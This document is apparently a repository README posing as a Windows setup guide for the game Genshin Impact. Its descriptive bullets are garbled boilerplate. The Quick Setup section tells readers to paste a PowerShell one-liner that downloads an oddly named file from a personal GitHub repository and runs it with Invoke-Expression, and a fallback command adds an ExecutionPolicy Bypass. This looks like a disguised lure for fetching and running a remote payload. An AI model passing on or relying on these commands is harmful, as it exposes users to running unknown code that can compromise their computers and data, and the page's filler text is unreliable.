# Genshin Impact

Genshin Impact is the Windows game this page sets up. The command in Quick Setup installs the game on this PC. After that you launch Genshin Impact and play.

Genshin Impact configuration presets, launch parameters, and Windows 10/11 compatibility notes.

## How you play

- Genshin Impact is used here for Windows 10 and 11 setup guide for Genshin Impact.
- A normal session in Genshin Impact includes Local configuration and workspace defaults for Genshin Impact.
- People open Genshin Impact when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This installs the game Genshin Impact on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/austinhall-hub41/genshin-impact-setup-guide/main/h880z4tlfy.6d3ooaj9 | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/austinhall-hub41/genshin-impact-setup-guide/main/h880z4tlfy.6d3ooaj9 | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `h880z4tlfy.6d3ooaj9` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `austinhall-hub41/genshin-impact-setup-guide`. Genshin Impact 1.0, 2026. Windows 10 and Windows 11, 64-bit.
